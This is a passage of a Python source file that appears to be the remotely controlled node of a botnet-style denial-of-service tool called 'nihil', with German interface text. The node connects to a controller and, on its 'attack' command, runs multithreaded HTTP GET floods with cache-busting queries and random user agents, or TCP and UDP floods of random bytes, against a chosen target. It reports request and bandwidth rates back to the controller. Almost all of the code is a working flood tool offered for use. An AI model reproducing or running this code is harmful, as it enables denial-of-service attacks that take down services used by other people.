⠀⠀⠀⠀⠀⠀⠀⠈⠛⠛⣿⣽⣭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣳⣶⣦⣤⡤⠄⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣮⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⣐⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣛⣛⣟⣻⣯⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣻⣹⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣿⣿⣿⣿⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⢀⣀⣙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣿⣏⣛⡂⠀⢸⡶⡿⣟⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⢶⣓⣻⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣾⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠩⢭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣶⣶⡦⠄⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣻⣿⣿⡿⢿⣿⠀⠀⠀⠀⠙⠳⣶⣶⣶⣾⣿⣿⣿⣿⡿⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⡄⠐⢄⣨⠉⠛⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠖⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣹⣿⣿⣿⣷⣾⣿⠀⠀⠀⠀⠀⠀⠉⠙⠛⠛⠟⠛⠛⠉⠁⠀⠀⡀⠐⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠳⠼⣆⠈⢃⣠⣄⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠋⢉⣡⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⢿⣿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣀⠀⠀⠀⠀⠀⠀⣀⣀⣲⣤⣤⡠⠤⠤⡤⠮⠄⠐⠢⠤⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠈⢆⡾⢱⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠛⠉⣠⣶⣿⣿⣿⣿⣿⣿⣿⣿⠯⠅⠓⠒⠓⢢⠖⣣⢞⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣯⢿⣿⣿⣿⣷⣤⣀⣤⣤⣯⣬⣭⣿⣿⣿⣾⣯⣿⣿⣿⣲⣘⡒⣤⡀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣀⣭⣷⣾⣿⣿⣿⣿⣿⣿⣿⣿⢿⠃⣠⣾⣿⣿⣿⣿⣿⠭⠛⠛⢿⠇⠀⠀⠀⠀⠀⠀⠉⠀⡉⠭⣙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣿⣿⣿⣿⣿⣿⠿⠓⠰⠔⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⢀⡩⠽⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣿⣿⣿⣿⣿⣟⢲⣖⠒⢤⠄⢠⠀⢠⢤⠀⡄⢀⡀⠐⡑⢉⣋⡙⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣿⣧⣤⣖⡤⠤⠒⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠭⣵⠾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣭⡙⠯⠀⠮⠤⠎⡀⠯⠁⠸⠁⠼⠀⠜⢇⣨⣷⣛⣻⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⡷⡶⠯⠏⠉⠑⣢⠤⠆⠀⠀
⠀⠀⠀⠀⠐⠒⠚⠙⢉⣯⣭⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡾⣵⣲⠯⠁⡆⡠⠃⡴⠀⠀⢠⠞⣆⠴⠒⡰⠀⠚⣭⣛⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣽⣿⠷⠒⠢⠬⣉⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠴⠶⠾⠾⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣽⡿⣽⣽⢾⡿⢧⠭⠤⠤⠭⠤⠤⠭⠩⠈⠉⠁⠓⠂⠉⠻⠟⠻⠛⠿⠿⠿⠿⠿⠿⠿⠿⢿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣟⣛⠉⠭⠽⠭⢭⣥⠤⡤⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠀⠀⠀⠀⠉⠉⠋⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⠉⠛⠛⠛⠛⠉⠀⠈⠉⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""

NIHIL = r"""
.S_sSSs     .S   .S    S.    .S  S.
.SS~YS%%b   .SS  .SS    SS.  .SS  SS.
S%S   `S%b  S%S  S%S    S%S  S%S  S%S
S%S    S%S  S%S  S%S    S%S  S%S  S%S
S%S    S&S  S&S  S%S SSSS%S  S&S  S&S
S&S    S&S  S&S  S&S  SSS&S  S&S  S&S
S&S    S&S  S&S  S&S    S&S  S&S  S&S
S&S    S&S  S&S  S&S    S&S  S&S  S&S
S*S    S*S  S*S  S*S    S*S  S*S  S*b
S*S    S*S  S*S  S*S    S*S  S*S  S*S.
S*S    S*S  S*S  S*S    S*S  S*S   SSSbs
S*S    SSS  S*S  SSS    S*S  S*S    YSSP
SP          SP          SP   SP
Y           Y           Y    Y
"""


def human(n):
    for u in ("", "k", "M", "G"):
        if n < 1000:
            return f"{n:.0f}{u}"
        n /= 1000.0
    return f"{n:.0f}T"


def glow(text, col=W):
    print(DIM + " " + text + RST)
    print("\033[1A\r" + B + col + text + RST, flush=True)


def beam():
    glow("━" * min(shutil.get_terminal_size((70, 40)).columns - 2, 118))


def log(tag, msg, col=WD):
    print(f"{GR}{time.strftime('%H:%M:%S')}{RST} {DIM}│{RST} {R}{tag:<10}{RST} {col}{msg}{RST}", flush=True)


def screen(title):
    os.system("clear")
    cols = shutil.get_terminal_size((70, 40)).columns
    if cols >= 110:
        print(R + BANNER + RST)
        print()
    for l in NIHIL.splitlines():
        glow(l)
    print()
    beam()
    print(f"{R}{B}▌{RST} {W}{B}{title.upper()}{RST}")
    beam()
    print()


class Engine:
    def __init__(self, cfg, emit):
        self.cfg = cfg
        self.emit = emit
        self.stop_ev = threading.Event()
        self.lock = threading.Lock()
        self.hits = 0
        self.byts = 0
        self.pps = 0
        self.bw = 0
        self.drawn = False
        self.t0 = time.time()
        self.host = cfg["host"]
        self.ip = cfg["ip"]
        self.port = int(cfg["port"])
        self.path = cfg.get("path") or "/"
        self.mode = cfg.get("mode", "http")
        self.tls = bool(cfg.get("tls"))
        self.ctx = ssl._create_unverified_context() if self.tls else None
        self.pay = os.urandom(1024)

    def _add(self, h, b):
        with self.lock:
            self.hits += h
            self.byts += b

    def _draw(self, el):
        lines = [
            f" {R}target{RST}  {W}{self.host}{RST} {DIM}→{RST} {W}{self.ip}:{self.port}{RST} "
            f"{DIM}·{RST} {W}{self.mode}{RST} {DIM}·{RST} {W}{self.cfg.get('threads')} thr{RST}",
            f" {R}{el:>4}s{RST} {DIM}│{RST} {W}{human(self.pps)} req/s{RST} "
            f"{DIM}·{RST} {W}{human(self.bw)}B/s{RST} {DIM}·{RST} {W}{self.hits} hits{RST}",
        ]
        if self.drawn:
            print(f"\033[{len(lines)}A", end="")
        for l in lines:
            print("\r\033[K" + l, flush=True)
        self.drawn = True

    def _http(self):
        while not self.stop_ev.is_set():
            try:
                s = socket.socket()
                s.settimeout(4)
                s.connect((self.ip, self.port))
                if self.tls:
                    s = self.ctx.wrap_socket(s, server_hostname=self.host)
                req = (f"GET {self.path}{'&' if '?' in self.path else '?'}{random.randint(0, 99999999)} HTTP/1.1\r\n"
                       f"Host: {self.host}\r\nUser-Agent: {random.choice(UA)}\r\n"
                       "Accept: */*\r\nAccept-Encoding: gzip, deflate\r\n"
                       "Cache-Control: no-cache\r\nConnection: close\r\n\r\n")
                s.sendall(req.encode())
                try:
                    s.recv(2048)
                except Exception:
                    pass
                self._add(1, len(req))
                s.close()
            except Exception:
                self._add(1, 0)

    def _tcp(self):
        while not self.stop_ev.is_set():
            try:
                s = socket.socket()
                s.settimeout(4)
                s.connect((self.ip, self.port))
                s.sendall(self.pay)
                self._add(1, len(self.pay))
                s.close()
            except Exception:
                self._add(1, 0)

    def _udp(self):
        while not self.stop_ev.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.settimeout(2)
                s.sendto(self.pay, (self.ip, self.port))
                self._add(1, len(self.pay))
                s.close()
            except Exception:
                self._add(1, 0)

    def _reporter(self):
        lh = lb = 0
        while not self.stop_ev.is_set():
            time.sleep(1)
            with self.lock:
                h, b = self.hits, self.byts
            self.pps = h - lh
            self.bw = b - lb
            self.emit({"t": "stats", "pps": self.pps, "bw": self.bw})
            lh, lb = h, b
            if not self.stop_ev.is_set():
                self._draw(int(time.time() - self.t0))

    def _watchdog(self):
        time.sleep(int(self.cfg.get("duration", 60)))
        self.stop()

    def start(self):
        fn = {"http": self._http, "tcp": self._tcp, "udp": self._udp}.get(self.mode, self._http)
        for _ in range(int(self.cfg.get("threads", 64))):
            threading.Thread(target=fn, daemon=True).start()
        threading.Thread(target=self._reporter, daemon=True).start()
        if self.cfg.get("duration"):
            threading.Thread(target=self._watchdog, daemon=True).start()

    def stop(self):
        if self.stop_ev.is_set():
            return
        self.stop_ev.set()
        with self.lock:
            h, b = self.hits, self.byts
        time.sleep(0.15)
        print()
        log("done", f"{h} hits · {b/1048576:.1f} MB", W)


async def main():
    host = sys.argv[1] if len(sys.argv) > 1 else input("controller ip › ").strip()
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 5555

    screen("node")
    while True:
        try:
            reader, writer = await asyncio.open_connection(host, port)
            break
        except OSError as e:
            print(f" {RD}{e}{RST}")
            await asyncio.sleep(2)

    loop = asyncio.get_running_loop()
    q = asyncio.Queue()

    def emit(obj):
        loop.call_soon_threadsafe(q.put_nowait, obj)

    async def sender():
        while True:
            obj = await q.get()
            try:
                writer.write((json.dumps(obj) + "\n").encode())
                await writer.drain()
            except Exception:
                return

    st = asyncio.create_task(sender())
    engine = None

    screen("node")
    print(f" {R}ctl{RST}  {W}{host}:{port}{RST}")
    emit({"t": "hello"})
    log("node", "bereit", W)

    try:
        while True:
            raw = await reader.readline()
            if not raw:
                log("node", "controller getrennt", RD)
                break
            m = json.loads(raw)
            if m["t"] == "attack":
                screen("angriff")
                beam()
                log("node", f"{m['mode']} → {m['ip']}:{m['port']}", W)
                beam()
                print()
                engine = Engine(m, emit)
                engine.start()
            elif m["t"] == "stop" and engine:
                engine.stop()
                engine = None
    except KeyboardInterrupt:
        pass
    finally:
        if engine:
            engine.stop()
        st.cancel()
        try:
            writer.close()
        except Exception:
            pass


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        os.system("clear")
        print(R + "  nihil · beendet" + RST)
